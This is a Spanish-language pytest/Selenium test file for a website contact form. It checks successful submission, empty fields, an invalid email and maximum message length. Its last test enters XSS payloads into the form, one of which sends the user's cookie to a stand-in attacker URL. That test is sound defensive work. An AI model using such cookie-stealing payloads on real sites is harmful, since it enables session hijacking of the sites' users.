import pytest
import time
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import TimeoutException, NoSuchElementException
from utils.helpers import wait_for_element, check_element_exists, generate_random_string, generate_random_email, scroll_to_element, click_element, get_alert_text


class TestContacto:

    @pytest.fixture(autouse=True)
    def setup(self, driver, contacto_page):
        contacto_page()
        try:
            WebDriverWait(driver, 10).until(
                EC.presence_of_element_located((By.ID, "contactForm"))
            )
        except TimeoutException:
            pytest.fail("No se pudo cargar la página de contacto")

    def test_enviar_contacto_exitoso(self, driver, screenshot_on_failure):
        driver.save_screenshot('screenshots/contacto_inicial.png')
        nombre = f"Usuario de Prueba {generate_random_string(5)}"
        email = generate_random_email()
        asunto = f"Asunto de prueba {generate_random_string(5)}"
        mensaje = f"Este es un mensaje de prueba generado automáticamente para verificar el funcionamiento del formulario de contacto. {generate_random_string(20)}"
        driver.find_element(By.ID, "nombre").send_keys(nombre)
        driver.find_element(By.ID, "email").send_keys(email)
        driver.find_element(By.ID, "asunto").send_keys(asunto)
        driver.find_element(By.ID, "mensaje").send_keys(mensaje)
        driver.save_screenshot('screenshots/contacto_form_lleno.png')
        scroll_to_element(driver, driver.find_element(By.ID, "submitButton"))
        driver.find_element(By.ID, "submitButton").click()
        alert = WebDriverWait(driver, 10).until(
            EC.visibility_of_element_located((By.CLASS_NAME, "alert-success"))
        )
        driver.save_screenshot('screenshots/contacto_envio_exitoso.png')
        assert "¡Mensaje enviado con éxito!" in alert.text, f"El mensaje de éxito no es el esperado: {alert.text}"
        assert driver.find_element(By.ID, "nombre").get_attribute("value") == "", "El campo nombre no se limpió después del envío"
        assert driver.find_element(By.ID, "email").get_attribute("value") == "", "El campo email no se limpió después del envío"
        assert driver.find_element(By.ID, "asunto").get_attribute("value") == "", "El campo asunto no se limpió después del envío"
        assert driver.find_element(By.ID, "mensaje").get_attribute("value") == "", "El campo mensaje no se limpió después del envío"

    def test_enviar_contacto_campos_vacios(self, driver, screenshot_on_failure):
        driver.save_screenshot('screenshots/contacto_inicial_campos_vacios.png')
        
        scroll_to_element(driver, driver.find_element(By.ID, "submitButton"))
        driver.find_element(By.ID, "submitButton").click()
        
        time.sleep(1)
        
        driver.save_screenshot('screenshots/contacto_validacion_campos_vacios.png')
        
        form = driver.find_element(By.ID, "contactForm")
        assert "was-validated" in form.get_attribute("class"), "El formulario no muestra la clase de validación"
        
        invalid_fields = driver.find_elements(By.CSS_SELECTOR, ".is-invalid, :invalid")
        assert len(invalid_fields) >= 4, f"No se encontraron todos los campos marcados como inválidos, solo {len(invalid_fields)}"
        
        success_alerts = driver.find_elements(By.CLASS_NAME, "alert-success")
        assert len(success_alerts) == 0, "Se mostró un mensaje de éxito a pesar de tener campos vacíos"

    def test_enviar_contacto_email_invalido(self, driver, screenshot_on_failure):
        driver.save_screenshot('screenshots/contacto_inicial_email_invalido.png')
        
        nombre = f"Usuario de Prueba {generate_random_string(5)}"
        email_invalido = "correo_invalido"
        asunto = f"Asunto de prueba {generate_random_string(5)}"
        mensaje = f"Este es un mensaje de prueba con email inválido. {generate_random_string(20)}"
        
        driver.find_element(By.ID, "nombre").send_keys(nombre)
        driver.find_element(By.ID, "email").send_keys(email_invalido)
        driver.find_element(By.ID, "asunto").send_keys(asunto)
        driver.find_element(By.ID, "mensaje").send_keys(mensaje)
        
        driver.save_screenshot('screenshots/contacto_form_email_invalido.png')
        
        scroll_to_element(driver, driver.find_element(By.ID, "submitButton"))
        driver.find_element(By.ID, "submitButton").click()
        
        time.sleep(1)
        
        driver.save_screenshot('screenshots/contacto_validacion_email_invalido.png')
        
        form = driver.find_element(By.ID, "contactForm")
        assert "was-validated" in form.get_attribute("class"), "El formulario no muestra la clase de validación"
        
        email_field = driver.find_element(By.ID, "email")
        assert email_field.get_attribute("validity").get("valid") is False or "is-invalid" in email_field.get_attribute("class"), "El campo de email no está marcado como inválido"
        
        success_alerts = driver.find_elements(By.CLASS_NAME, "alert-success")
        assert len(success_alerts) == 0, "Se mostró un mensaje de éxito a pesar de tener un email inválido"

    def test_enviar_contacto_mensaje_limite(self, driver, screenshot_on_failure):
        driver.save_screenshot('screenshots/contacto_inicial_mensaje_limite.png')
        
        nombre = f"Usuario de Prueba Límite"
        email = generate_random_email()
        asunto = f"Asunto de prueba límite"
        mensaje_maximo = "M" * 500
        
        driver.find_element(By.ID, "nombre").send_keys(nombre)
        driver.find_element(By.ID, "email").send_keys(email)
        driver.find_element(By.ID, "asunto").send_keys(asunto)
        
        mensaje_input = driver.find_element(By.ID, "mensaje")
        maxlength = mensaje_input.get_attribute("maxlength")
        if maxlength:
            mensaje_maximo = "M" * int(maxlength)
        
        mensaje_input.send_keys(mensaje_maximo)
        
        driver.save_screenshot('screenshots/contacto_form_mensaje_limite.png')
        
        scroll_to_element(driver, driver.find_element(By.ID, "submitButton"))
        driver.find_element(By.ID, "submitButton").click()
        
        time.sleep(3)
        
        driver.save_screenshot('screenshots/contacto_envio_mensaje_limite.png')
        
        success_alerts = driver.find_elements(By.CLASS_NAME, "alert-success")
        
        if len(success_alerts) > 0:
            assert "¡Mensaje enviado con éxito!" in success_alerts[0].text, f"El mensaje de éxito no es el esperado: {success_alerts[0].text}"
        else:
            # Si no hay mensaje de éxito, verificar si hay mensajes de validación
            form = driver.find_element(By.ID, "contactForm")
            if "was-validated" in form.get_attribute("class"):
                mensaje_field = driver.find_element(By.ID, "mensaje")
                assert mensaje_field.get_attribute("validity").get("valid") is False or "is-invalid" in mensaje_field.get_attribute("class"), "El campo de mensaje no está marcado como inválido a pesar de tener la longitud máxima"
                pytest.fail(f"El sistema rechazó un mensaje con la longitud máxima permitida ({maxlength} caracteres)")
            else:
                pytest.fail("El sistema no procesó el formulario y no mostró mensajes de validación ni de éxito")

    def test_enviar_contacto_xss_injection(self, driver, screenshot_on_failure):
        """
        Historia de usuario: Como sistema, quiero validar que los datos ingresados
        no contengan código malicioso para garantizar la seguridad del sistema.
        """
        driver.save_screenshot('screenshots/contacto_inicial_xss.png')
        
        nombre = "<script>alert('XSS')</script>Usuario"
        email = "test@example.com"
        asunto = "<img src='x' onerror='alert(\'XSS\')'>Asunto"
        mensaje = "Mensaje normal con <script>document.location='http://attacker.com/steal.php?cookie='+document.cookie</script>"
        
        driver.find_element(By.ID, "nombre").send_keys(nombre)
        driver.find_element(By.ID, "email").send_keys(email)
        driver.find_element(By.ID, "asunto").send_keys(asunto)
        driver.find_element(By.ID, "mensaje").send_keys(mensaje)
        
        driver.save_screenshot('screenshots/contacto_form_xss.png')
        
        scroll_to_element(driver, driver.find_element(By.ID, "submitButton"))
        driver.find_element(By.ID, "submitButton").click()
        
        time.sleep(3)
        
        driver.save_screenshot('screenshots/contacto_envio_xss.png')
        
        success_alerts = driver.find_elements(By.CLASS_NAME, "alert-success")
        
        if len(success_alerts) > 0:
            assert "¡Mensaje enviado con éxito!" in success_alerts[0].text, f"El mensaje de éxito no es el esperado: {success_alerts[0].text}"
        else:
            form = driver.find_element(By.ID, "contactForm")
            if "was-validated" in form.get_attribute("class"):
                email_field = driver.find_element(By.ID, "email")
                if email_field.get_attribute("validity").get("valid") is False:
                    pass
                else:
                    pytest.fail("El sistema rechazó el formulario posiblemente debido a la detección de XSS, pero no mostró un mensaje claro")
            else:
                pytest.fail("El sistema no procesó el formulario y no mostró mensajes de validación ni de éxito")